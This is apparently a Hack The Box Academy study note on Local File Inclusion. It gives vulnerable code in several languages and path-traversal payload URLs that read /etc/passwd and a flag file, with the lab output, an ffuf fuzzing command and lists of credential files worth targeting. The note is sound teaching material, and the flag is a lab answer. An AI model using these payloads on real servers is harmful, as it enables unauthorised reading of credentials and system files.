# 📂 File Inclusion  
*Explore the hidden gateways within web applications where unguarded file paths become portals for intrusion and control.*

> *“Beware the doors left ajar — through them, the shadows creep silently into the heart of the system.”*

---

### 🔶 Chapter 1: Intro to File Inclusions
- Local File Inclusion (LFI)
- Examples of Vulnerable Code
- Read vs Execute
### 🟠 Chapter 2: Local File Inclusion (LFI)
- Basic LFI
- Path Traversal
- Filename Prefix
- Appended Extensions
- Second-Order Attacks

---

<details>
<summary><h2>🔶 Intro to File Inclusions</h2></summary>

Many modern back-end languages (PHP, JavaScript, Java) use HTTP parameters to specify what is shown on the page, enabling **dynamic web pages**, reducing script size, and simplifying code. A parameter specifies which resource is displayed — e.g. `/index.php?page=about`, where `index.php` sets static content (header/footer) and pulls dynamic content from `about.php`. If these functionalities are **not securely coded**, an attacker can manipulate the parameter to display any local file on the server — a **Local File Inclusion (LFI)** vulnerability.

LFI can lead to:

| Impact | Consequence |
|---|---|
| **Source code disclosure** | Test leaked code for further (unknown) vulnerabilities |
| **Sensitive data exposure** | Enumerate the server, leak credentials/keys for direct access |
| **Remote code execution** | Under specific conditions, compromise the entire back-end |

<details>
<summary><h3>Local File Inclusion (LFI)</h3></summary>

The most common place to find LFI is in **templating engines**. To keep the application consistent across pages, a templating engine renders the common static parts (header, nav bar, footer) and dynamically loads the content that changes between pages — otherwise every page would need editing whenever a static part changes.

A common pattern is a `?language` GET parameter: changing the language (e.g. `?language=es`) may change the directory the application loads pages from (e.g. `/en/` or `/es/`). If the attacker controls the path being loaded, it may be possible to read other files and potentially reach remote code execution.

</details>

<details>
<summary><h3>Examples of Vulnerable Code</h3></summary>

File Inclusion vulnerabilities occur across popular web servers and frameworks (PHP, NodeJS, Java, .NET). Each has a slightly different approach to including local files, but all share one thing: **loading a file from a specified path**.

> **Note:** This module focuses on **PHP web applications on a Linux back-end**, but most techniques work on other frameworks.

**PHP** — `include()` loads a local or remote file. If the path comes from a user-controlled parameter without filtering/sanitization, it is vulnerable:

```php
if (isset($_GET['language'])) {
    include($_GET['language']);
}
```

> The same applies to `include_once()`, `require()`, `require_once()`, `file_get_contents()`, and others.

**NodeJS** — a GET parameter controls what data is written to the page:

```javascript
if(req.query.language) {
    fs.readFile(path.join(__dirname, req.query.language), function (err, data) {
        res.write(data);
    });
}
```

The Express.js `render()` function taking the parameter from the **URL path** (e.g. `/about/en`):

```javascript
app.get("/about/:language", function(req, res) {
    res.render(`/${req.params.language}/about.html`);
});
```

**Java** — using the `include` function:

```jsp
<c:if test="${not empty param.language}">
    <jsp:include file="<%= request.getParameter('language') %>" />
</c:if>
```

The `import` function may render a local file or a URL:

```jsp
<c:import url="<%= request.getParameter('language') %>"/>
```

**.NET** — `Response.WriteFile` takes a file path and writes its content to the response:

```cs
@if (!string.IsNullOrEmpty(HttpContext.Request.Query['language'])) {
    <% Response.WriteFile("<% HttpContext.Request.Query['language'] %>"); %> 
}
```

The `@Html.Partial()` function renders the specified file into the template:

```cs
@Html.Partial(HttpContext.Request.Query['language'])
```

The `include` function may render local files or remote URLs, and may also **execute** them:

```cs
<!--#include file="<% HttpContext.Request.Query['language'] %>"-->
```

</details>

<details>
<summary><h3>Read vs Execute</h3></summary>

The critical distinction: some functions only **read** file content, while others also **execute** the file. Some allow **remote URLs**, others only local files. Executing files may lead to code execution; reading only discloses source code.

| Function | Read Content | Execute | Remote URL |
|---|:---:|:---:|:---:|
| **PHP** | | | |
| `include()` / `include_once()` | ✅ | ✅ | ✅ |
| `require()` / `require_once()` | ✅ | ✅ | ❌ |
| `file_get_contents()` | ✅ | ❌ | ✅ |
| `fopen()` / `file()` | ✅ | ❌ | ❌ |
| **NodeJS** | | | |
| `fs.readFile()` | ✅ | ❌ | ❌ |
| `fs.sendFile()` | ✅ | ❌ | ❌ |
| `res.render()` | ✅ | ✅ | ❌ |
| **Java** | | | |
| `include` | ✅ | ❌ | ❌ |
| `import` | ✅ | ✅ | ✅ |
| **.NET** | | | |
| `@Html.Partial()` | ✅ | ❌ | ❌ |
| `@Html.RemotePartial()` | ✅ | ❌ | ✅ |
| `Response.WriteFile()` | ✅ | ❌ | ❌ |
| `include` | ✅ | ✅ | ✅ |

> Even read-only disclosure is critical: leaked source may reveal other vulnerabilities, database keys, admin credentials, or other sensitive information.

</details>

</details>

<details>
<summary><h2>🟠 Local File Inclusion (LFI)</h2></summary>

Exploiting File Inclusion to read the content of local files on the back-end server. Two common readable files present on most servers:

| OS | File |
|---|---|
| Linux | `/etc/passwd` |
| Windows | `C:\Windows\boot.ini` |

<details>
<summary><h3>Basic LFI</h3></summary>

A web app lets users switch language (English/Spanish). Selecting Spanish sets a `language` parameter to the loaded file:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/index.php?language=es.php
```

</td></tr>
</table>

If the app is including a file into the page, the parameter can be swapped to read a different local file by its **absolute path**:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/index.php?language=/etc/passwd
```

</td></tr>
</table>

This works directly when the whole input is passed into `include()` with no additions:

```php
include($_GET['language']);
```

</details>

<details>
<summary><h3>Path Traversal</h3></summary>

When developers prepend a directory to the parameter, an absolute path fails:

```php
include("./languages/" . $_GET['language']);
```

`?language=/etc/passwd` → `./languages//etc/passwd` (does not exist). Bypass by **traversing directories** with `../` (parent directory) until reaching root `/`, then the absolute path:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/index.php?language=../../../../etc/passwd
```

</td></tr>
</table>

> Using `../` at root `/` keeps you at root — so adding `../` extra times never breaks the path (even 100 times).

> **Tip:** Find the **minimum** number of `../` that works — cleaner for reports/exploits. With `/var/www/html/` you are 3 directories from root, so `../../../` suffices.

> **Note:** PHP errors are enabled here for educational purposes only — production apps should never show them. All attacks work without relying on errors.

</details>

<details>
<summary><h3>Filename Prefix</h3></summary>

When input is appended after a **prefix string**:

```php
include("lang_" . $_GET['language']);
```

`../../../etc/passwd` → `lang_../../../etc/passwd` (invalid). Bypass by prefixing a `/` so the prefix is treated as a directory:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/index.php?language=/../../../etc/passwd
```

</td></tr>
</table>

> **Note:** May not always work (e.g. a `lang_/` directory may not exist). Prefixes can also break other techniques like PHP wrappers/filters or RFI.

</details>

<details>
<summary><h3>Appended Extensions</h3></summary>

When an extension is appended to the parameter (common, and restricts inclusion to PHP files):

```php
include($_GET['language'] . ".php");
```

`?language=/etc/passwd` → `/etc/passwd.php` (does not exist). Several bypass techniques for this are covered in later sections.

> **Exercise:** Try reading a PHP file (e.g. `index.php`) via LFI and observe whether you get its source code or whether it gets rendered as HTML instead.

</details>

<details>
<summary><h3>Second-Order Attacks</h3></summary>

A more advanced LFI where the malicious path is stored first, then used by a **different** functionality — hence *second order*.

Example: an app downloads an avatar via `/profile/$username/avatar.png`. Registering with a malicious username (`../../../etc/passwd`) **poisons** the database entry. Later, the avatar-download function uses the poisoned `username` to pull the target file instead.

Developers overlook this because they protect direct input (e.g. `?page`) but **trust values pulled from their own database**.

> **Approach:** Spot a function that pulls a file based on a value you *indirectly* control, then control that value to exploit it.

</details>

<details>
<summary><h3>Lab — /etc/passwd Disclosure</h3></summary>

Reading `/etc/passwd` via path traversal against the lab target:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/index.php?language=../../../../../../../../etc/passwd
```

</td></tr>
</table>

<table width="100%">
<tr><td> 📄 <b>Response — /etc/passwd (excerpt)</b> </td></tr>
<tr><td>

```
root:x:0:0:root:/root:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
mysql:x:101:102:MySQL Server,,,:/nonexistent:/bin/false
barry:x:1000:1000::/home/barry:/bin/sh
```

</td></tr>
</table>

> The `barry` account (UID 1000, `/home/barry`) identifies a real interactive user on the back-end.

**Reading `/etc/passwd`** — tell real/interactive users from service accounts by two fields:

```
name:x:UID:GID:comment:home:SHELL
```

| Field | Real user | Service account |
|---|---|---|
| **Shell** (last) | `/bin/bash`, `/bin/sh` | `/usr/sbin/nologin`, `/bin/false` |
| **UID** (3rd) | `0` (root) or `1000+` (humans) | `1–999` (system/services) |

> Filter interactive accounts quickly: `grep -E 'sh$' passwd.txt` → leaves only lines ending in `bash`/`sh` (e.g. `root`, `barry`) — the candidates for access, SSH keys in `/home`, or credential reuse.

Reading the target flag file (full path `/usr/share/flags/flag.txt`) — note the path must point at the **file**, not just the directory:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/index.php?language=../../../../../../../../usr/share/flags/flag.txt
```

</td></tr>
</table>

```
HTB{n3v3r_tru$t_u$3r_!nput}
```

</details>

<details>
<summary><h3>Filename Enumeration (complementary)</h3></summary>

> **Note:** complementary material — `include()` reads **files**, not directories, so an LFI cannot `ls` a folder directly. If the module covers this formally later, relocate it there.

When the target filename is unknown, strategies to discover it:

**1. Read source/config to find referenced paths**

| File | Reveals |
|---|---|
| `/var/www/html/config.php` | Paths, DB credentials |
| `/etc/apache2/sites-enabled/000-default.conf` | DocumentRoot, site paths |
| `.htaccess`, `robots.txt` | Referenced files/directories |

**2. System files that hint indirectly**

| File | Use |
|---|---|
| `/proc/self/cmdline` | How the process was launched (paths, args) |
| `/proc/self/environ` | Environment variables (paths, sometimes secrets) |
| `/etc/passwd` | User homes → where to look (`.ssh/id_rsa`, `.bash_history`) |
| `~/.bash_history` | Previously used commands → filenames touched |

**3. Fuzzing filenames with a wordlist** (most common when no hints exist):

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -u 'http://TARGET/index.php?language=../../../../FUZZ'
```

</td></tr>
</table>

> Filter by response size — an existing file changes the response size vs. the standard error.

**4. Common names by context**

| Context | Candidates |
|---|---|
| CTF / labs | `flag.txt`, `flag`, `user.txt`, `root.txt` |
| Real apps | `config.php`, `db.php`, `.env`, `settings.py`, `wp-config.php`, `credentials.txt` |

</details>

</details>

